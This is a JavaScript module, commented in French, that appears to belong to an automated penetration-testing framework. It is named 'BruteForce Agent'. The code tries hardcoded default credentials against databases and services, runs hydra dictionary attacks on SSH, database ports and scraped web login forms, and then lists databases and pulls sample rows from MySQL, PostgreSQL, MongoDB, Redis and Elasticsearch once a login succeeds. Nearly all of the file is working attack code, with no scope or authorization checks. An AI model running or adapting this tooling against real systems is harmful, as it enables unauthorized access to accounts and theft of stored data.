/**
 * OMNI BruteForce Agent V2 — attaques d'authentification intelligentes
 *
 * Stratégie senior :
 *   1. Lister les services d'authentification du profil (ssh, ftp, mysql, rdp…)
 *   2. Tenter les identifiants par défaut PAR PRODUIT (mysql root/root, tomcat admin/admin)
 *   3. Hydra ciblé avec les meilleures listes (users top → pass top)
 *   4. SI SUCCÈS sur un SGBD (mysql/mssql/postgres) → dump direct des bases (demande "dump-db")
 *   5. Pas de brute-force aveugle : priorité aux services réels du profil
 */
'use strict';

const fs = require('fs');
const { AgentBase } = require('./base');

// Identifiants par défaut les plus fréquents par produit SGBD / admin
const DEFAULT_CREDS = {
  mysql: [['root', ''], ['root', 'root'], ['root', 'password'], ['admin', 'admin'], ['root', 'toor']],
  mssql: [['sa', ''], ['sa', 'sa'], ['sa', 'password'], ['admin', 'password']],
  postgres: [['postgres', 'postgres'], ['postgres', 'password'], ['admin', 'admin']],
  mongodb: [['admin', 'admin'], ['root', 'root'], ['admin', 'password']],
  redis: [['default', ''], ['redis', 'redis']],
  elasticsearch: [['elastic', 'changeme'], ['admin', 'admin']],
  oracle: [['system', 'oracle'], ['system', 'manager'], ['sys', 'change_on_install']],
  tomcat: [['tomcat', 'tomcat'], ['admin', 'admin'], ['tomcat', 's3cret'], ['admin', 'manager']],
  phpmyadmin: [['root', 'root'], ['root', ''], ['admin', 'admin']],
  ssh: [['root', 'root'], ['root', 'toor'], ['admin', 'admin'], ['ubuntu', 'ubuntu']],
};

// Mapping ports connus vers service (fallback si nmap n'a pas identifié)
const GUESS = { 21: 'ftp', 22: 'ssh', 23: 'telnet', 3306: 'mysql', 1433: 'mssql', 25: 'smtp', 110: 'pop3', 143: 'imap', 3389: 'rdp', 5900: 'vnc', 389: 'ldap', 5432: 'postgres', 5060: 'sip', 6379: 'redis', 9200: 'elasticsearch', 27017: 'mongodb', 1521: 'oracle', 11211: 'memcached', 5985: 'winrm', 2375: 'docker' };
const DB_DUMPABLE = { mysql: [3306, 3307], mssql: [1433], postgres: [5432], mongodb: [27017, 27018], redis: [6379], elasticsearch: [9200] };

class BruteForceAgent extends AgentBase {
  constructor(opts = {}) { super({ name: 'bruteforce', ...opts }); }
  setConfig(cfg = {}) { this.threads = cfg.threads || 12; this.wordlistDir = cfg.wordlistDir || process.env.HOME + '/pentest/wordlists'; return this; }

  async execute(target, ctx = {}) {
    const { profile = {} } = ctx;
    const host = profile.ip || this._normalize(target);
    const services = profile.services || {};
    const ports = Object.keys(services).map(x => +x);
    const portMap = { ...GUESS };
    for (const [p, s] of Object.entries(services || {})) portMap[+p] = s.name || GUESS[+p] || String(p);

    // 1. Sélection des services brute-forçables
    const candidates = [];
    const seen = new Set();
    for (const p of ports) {
      const svc = String(portMap[p] || '').toLowerCase().split(' ')[0];
      if (['ssh', 'ftp', 'telnet', 'mysql', 'mssql', 'smtp', 'pop3', 'imap', 'rdp', 'vnc', 'ldap', 'postgres', 'sip', 'snmp', 'redis', 'mongodb', 'oracle', 'elasticsearch'].includes(svc) && !seen.has(svc)) {
        candidates.push({ service: svc, port: p }); seen.add(svc);
      }
    }
    // 1bis. Formulaire web détecté → brute-force http-form (login applicatif)
    // Scrap de la home : <form action="..."> + champ <input type="password"> = surface brute-forçable
    for (const web of profile.webApps || []) {
      const base = web.url;
      if (!base || seen.has('http-form')) continue;
      const page = await this.run(`curl -sk -m 8 "${base}" 2>/dev/null | grep -oE '<form[^>]*>|<input type="password"' | head -6`, { silent: true, timeout: 10000 });
      const hasForm = /<form/i.test(page.stdout) && /type="password"/i.test(page.stdout);
      if (hasForm) { candidates.push({ service: 'http-form', port: web.port, url: base }); seen.add('http-form'); }
    }
    if (!candidates.length) {
      this.log('Aucun service d\'authentification brute-forçable détecté', 'warn');
      return { findings: this.findings, logs: this.logLines, attempted: 0, dumps: [] };
    }

    // 2. Tentative identifiants par défaut (rapide, silencieux) — surtout SGBD
    let credsFound = [];
    for (const { service, port } of candidates) {
      const defaults = DEFAULT_CREDS[service];
      if (!defaults) continue;
      for (const [u, p] of defaults) {
        const ok = await this._tryCredService(service, host, port, u, p);
        if (ok) {
          credsFound.push({ service, port, user: u, pass: p, source: 'default-creds' });
          this.addFinding({ severity: 'critical', category: 'default-creds', title: `Identifiants par défaut acceptés : ${service}://${host}:${port} (${u}:${p})`, target: host, data: { service, port, user: u, pass: p } });
          break;
        }
      }
    }

    // 3. Hydra ciblé (max 4 services, prioritaires les SGBD puis les shells)
    const hydra = this.tool('hydra');
    let bfFound = [];
    if (hydra) {
      const ordered = [...candidates].sort((a, b) => (DB_DUMPABLE[a.service] ? -1 : 1) - (DB_DUMPABLE[b.service] ? -1 : 1));
      for (const cand of ordered.slice(0, 4)) {
        const { service, port } = cand;
        const users = this._wl('top-usernames-shortlist.txt') || this._fallbackFile(`${this.outputDir}/omni_users.txt`, 'root\nadmin\nadministrator\nuser\ntest\nmysql\nsa\npostgres\n');
        const pass = this._wl('2025-most-used-passwords.txt') || this._fallbackFile(`${this.outputDir}/omni_pass.txt`, 'admin\npassword\n123456\nroot\ntest\ntoor\nqwerty\n');

        // — Cas formulaire web (http-post-form) : scraper action + champs + critère
        if (service === 'http-form') {
          const page = await this.run(`curl -sk -m 8 "${cand.url}" 2>/dev/null`, { silent: true, timeout: 12000 });
          const html = page.stdout || '';
          const action = html.match(/<form[^>]*action=["']([^"']+)["']/i)?.[1] || '/login';
          const fields = [...html.matchAll(/<input[^>]+name=["']([^"']+)["']/gi)].map(m => m[1]);
          if (fields.length < 2) {
            this.log(`Formulaire sur ${cand.url} sans champs identifiables — skip`, 'warn');
            continue;
          }
          const pwIdx = fields.findIndex(f => /pass|pwd|motdepasse/i.test(f));
          const uField = fields.find(f => !/pass|pwd/i.test(f)) || fields[0];
          const pwField = pwIdx >= 0 ? fields[pwIdx] : fields[1];
          const crit = 'Identifiants non reconnus';
          const loginPath = (cand.url.replace(/^https?:\/\//, '').split('/')[0]) + (action.startsWith('/') ? action : '/' + action);
          this.log(`🔐 Hydra bruteforce formulaire ${cand.url} (${this.threads} threads)…`, 'step');
          // L'argument http-post-form est quoté : protège le '&' des données POST (bash -c)
          const r = await this.run(`hydra -L ${users} -P ${pass} -t ${this.threads} -f -o ${this.outputDir}/hydra_httpform_${port}.txt "http-post-form://${loginPath}:${uField}=^USER^&${pwField}=^PASS^:${crit}" 2>/dev/null | grep -E "login:|password:" | tail -20`, { timeout: 600000 });
          const hits = (r.stdout + r.stderr).split('\n').filter(l => /login:\s+\S+\s+password:\s+\S+/.test(l));
          const matches = (r.stdout + r.stderr).matchAll(/(?:login|user):\s*(\S+)\s+password:\s*(\S+)/gi);
          for (const m of matches) bfFound.push({ service: 'http-login', port, user: m[1], pass: m[2], source: 'hydra' });
          if (hits.length) {
            this.addFinding({ severity: 'critical', category: 'bruteforce-success', title: `Identifiants valides trouvés (formulaire) : ${bfFound.filter(f => f.service === 'http-login').map(f => f.user + ':' + f.pass).join(' | ')}`, target: host, detail: cand.url, evidence: hits.join('\n').slice(0, 1500) });
          } else {
            this.addFinding({ severity: 'info', category: 'bruteforce-neg', title: `Brute-force formulaire ${cand.url} : aucun identifiant dans le top dictionnaire`, target: host });
          }
          continue;
        }

        this.log(`🔐 Hydra bruteforce ${service}://${host}:${port} (${this.threads} threads)…`, 'step');
        const r = await this.run(`hydra -L ${users} -P ${pass} -t ${this.threads} -f -o ${this.outputDir}/hydra_${service}_${port}.txt -W 5 ${service}://${host}${port ? ':' + port : ''} 2>/dev/null | grep -E "login:|password:" | tail -20`, { timeout: 600000 });
        const hits = (r.stdout + r.stderr).split('\n').filter(l => /\[[0-9]+\]\[.*\]\s+host:|login:\s+\S+\s+password:\s+\S+/.test(l));
        const matches = (r.stdout + r.stderr).matchAll(/(?:login|user):\s*(\S+)\s+password:\s*(\S+)/gi);
        for (const m of matches) {
          bfFound.push({ service, port, user: m[1], pass: m[2], source: 'hydra' });
        }
        if (hits.length) {
          this.addFinding({ severity: 'critical', category: 'bruteforce-success', title: `Identifiants valides trouvés : ${service}://${host}:${port}`, detail: bfFound.map(f => `${f.user}:${f.pass}`).join(' | '), target: host, evidence: hits.join('\n').slice(0, 1500) });
        } else {
          this.addFinding({ severity: 'info', category: 'bruteforce-neg', title: `Brute-force ${service}://${host}:${port} : aucun identifiant dans le top dictionnaire`, target: host });
        }
      }
    } else {
      this.addFinding({ severity: 'medium', category: 'tool', title: 'Hydra non installé — bruteforce par dictionnaire ignoré (seuls les creds par défaut testés)' });
    }

    // 4. RAID : dump des bases si creds trouvés sur un SGBD
    const allFound = [...credsFound, ...bfFound];
    const dumps = [];
    for (const cred of allFound) {
      if (DB_DUMPABLE[cred.service]) {
        this.log(`🗄️  Dump ${cred.service}://${host}:${cred.port} avec ${cred.user}:${cred.pass}…`, 'step');
        try {
          const dump = await this._dumpDatabase(cred.service, host, cred.port, cred.user, cred.pass);
          if (dump && dump.databases.length) {
            dumps.push(dump);
            this.addFinding({ severity: 'critical', category: 'db-dump', title: `Dump ${cred.service} : ${dump.databases.length} base(s) (${dump.rows} lignes au total)`, detail: dump.databases.slice(0, 12).join(', '), target: host, evidence: `via ${cred.user}:${cred.pass}`, data: { cred, databases: dump.databases, rows: dump.rows, sample: dump.sample } });
          }
        } catch (e) { this.log(`Dump ${cred.service} échec: ${e.message}`, 'warn'); }
      }
    }

    return { findings: this.findings, logs: this.logLines, attempted: bfFound.length, dumps, creds: allFound };
  }

  // ── Tentative de connexion directe (creds par défaut) ──────────────────
  async _tryCredService(service, host, port, user, pass) {
    // mysql/client dépend de mysql-client installé — présence vérifiée
    const clients = { mysql: 'mysql', mssql: 'mssql-cli', postgres: 'psql', redis: 'redis-cli', mongodb: 'mongosh', elasticsearch: 'curl' };
    const client = clients[service];
    if (!client) return false;
    const inst = this.tool(client);
    // curl pour elasticsearch, redis-cli pour redis, sinon clients BD
    if (service === 'elasticsearch') {
      const r = await this.run(`curl -sk -m 6 -u "${user}:${pass}" "http://${host}:${port}/" 2>/dev/null | head -c 200`, { silent: true, timeout: 10000 });
      const body = (r.stdout + r.stderr).trim();
      return /"cluster_name"|"version"|"tagline"/.test(body) && !/401|403|Unauthorized/.test(body);
    }
    if (!inst) return false; // client non installé → on ne peut pas tester direct
    let cmd = '';
    if (service === 'mysql') cmd = `mysql -h ${host} -P ${port} -u'${user}' -p'${pass}' -e 'SELECT version()' 2>/dev/null | head -3`;
    else if (service === 'postgres') cmd = `PGPASSWORD='${pass}' psql -h ${host} -p ${port} -U ${user} -c 'SELECT version()' 2>/dev/null | head -3`;
    else if (service === 'redis') cmd = `redis-cli -h ${host} -p ${port} -a '${pass}' ping 2>/dev/null`;
    else if (service === 'mssql') return false;
    else if (service === 'mongodb') cmd = `mongosh "mongodb://${user}:${pass}@${host}:${port}/admin?authSource=admin" --quiet --eval 'JSON.stringify(db.runCommand({ping:1}))' 2>/dev/null | head -3`;
    const r = await this.run(cmd, { silent: true, timeout: 10000 });
    const out = r.stdout + r.stderr;
    if (service === 'mysql') return /version|^\d+\.\d+/.test(out) && !/Access denied|ERROR/.test(out);
    if (service === 'postgres') return /PostgreSQL|version/i.test(out) && !/password authentication|FATAL/.test(out);
    if (service === 'redis') return /PONG/i.test(out);
    if (service === 'mongodb') return /ok.*1/i.test(out);
    return false;
  }

  // ── Dump de base de données une fois les creds obtenus ─────────────────
  async _dumpDatabase(service, host, port, user, pass) {
    const dbPort = port || (DB_DUMPABLE[service] ? DB_DUMPABLE[service][0] : null);
    if (service === 'mysql') {
      const dbs = await this.run(`mysql -h ${host} -P ${dbPort} -u'${user}' -p'${pass}' -e 'SHOW DATABASES' 2>/dev/null | tail -n +2 | grep -vE "information_schema|performance_schema|mysql|sys|tmp" | head -20`, { silent: true, timeout: 20000 });
      const databases = dbs.stdout.split('\n').map(s => s.trim()).filter(Boolean).slice(0, 10);
      if (!databases.length) return null;
      let rows = 0; let sample = [];
      for (const db of databases.slice(0, 3)) {
        const tables = await this.run(`mysql -h ${host} -P ${dbPort} -u'${user}' -p'${pass}' -e 'USE ${db}; SHOW TABLES' 2>/dev/null | tail -n +2 | head -15`, { silent: true, timeout: 20000 });
        const tbls = tables.stdout.split('\n').map(s => s.trim()).filter(Boolean).slice(0, 5);
        for (const t of tbls) {
          const cnt = await this.run(`mysql -h ${host} -P ${dbPort} -u'${user}' -p'${pass}' -e 'SELECT COUNT(*) FROM ${db}.${t}' 2>/dev/null | tail -n +2`, { silent: true, timeout: 20000 });
          const n = parseInt(cnt.stdout.trim(), 10) || 0; rows += n;
          if (n > 0 && sample.length < 3) { const sn = await this.run(`mysql -h ${host} -P ${dbPort} -u'${user}' -p'${pass}' -e 'SELECT * FROM ${db}.${t} LIMIT 3' 2>/dev/null | head -6`, { silent: true, timeout: 20000 }); sample.push(`${db}.${t}:\n${sn.stdout.slice(0, 300)}`); }
        }
      }
      return { service, host, port: dbPort, databases, rows, sample };
    }
    if (service === 'postgres') {
      const dbs = await this.run(`PGPASSWORD='${pass}' psql -h ${host} -p ${dbPort} -U ${user} -qAt -c "SELECT datname FROM pg_database WHERE datistemplate = false" 2>/dev/null | head -20`, { silent: true, timeout: 20000 });
      const databases = dbs.stdout.split('\n').map(s => s.trim()).filter(Boolean).filter(d => !['postgres'].includes(d)).slice(0, 10);
      if (!databases.length) return null;
      return { service, host, port: dbPort, databases, rows: 0, sample: [] };
    }
    if (service === 'redis') {
      const info = await this.run(`redis-cli -h ${host} -p ${dbPort} -a '${pass}' info keyspace 2>/dev/null | head -10`, { silent: true, timeout: 15000 });
      return { service, host, port: dbPort, databases: ['keyspace'], rows: (info.stdout.match(/keys=(\d+)/)?.[1] || 0), sample: [info.stdout.slice(0, 300)] };
    }
    if (service === 'mongodb') {
      const dbs = await this.run(`mongosh "mongodb://${user}:${pass}@${host}:${dbPort}/admin?authSource=admin" --quiet --eval 'db.adminCommand("listDatabases").databases.map(d=>d.name).join("\\n")' 2>/dev/null | head -20`, { silent: true, timeout: 20000 });
      const databases = dbs.stdout.split('\n').map(s => s.trim()).filter(Boolean).filter(d => !['admin', 'local', 'config', 'system'].includes(d)).slice(0, 10);
      return databases.length ? { service, host, port: dbPort, databases, rows: 0, sample: [] } : null;
    }
    if (service === 'elasticsearch') {
      const dbs = await this.run(`curl -sk -m 8 -u "${user}:${pass}" "http://${host}:${dbPort}/_cat/indices?h=index&s=index" 2>/dev/null | head -20`, { silent: true, timeout: 12000 });
      const databases = dbs.stdout.split('\n').map(s => s.trim()).filter(Boolean).slice(0, 15);
      if (!databases.length) return null;
      const sample = await this.run(`curl -sk -m 8 -u "${user}:${pass}" "http://${host}:${dbPort}/${databases[0]}/_search?size=2" 2>/dev/null | head -c 400`, { silent: true, timeout: 12000 });
      return { service, host, port: dbPort, databases, rows: 0, sample: [sample.stdout.slice(0, 300)] };
    }
    return null;
  }

  _wl(name) {
    const p = `${this.wordlistDir}/${name}`;
    try { if (fs.existsSync(p)) return p; } catch { /* noop */ }
    return null;
  }
  _fallbackFile(p, content) {
    try { if (fs.existsSync(p)) return p; fs.writeFileSync(p, content); return p; } catch { return null; }
  }
  _normalize(t) { let s = String(t).trim(); s = s.replace(/^https?:\/\//, ''); return s.split('/')[0]; }
}

module.exports = BruteForceAgent;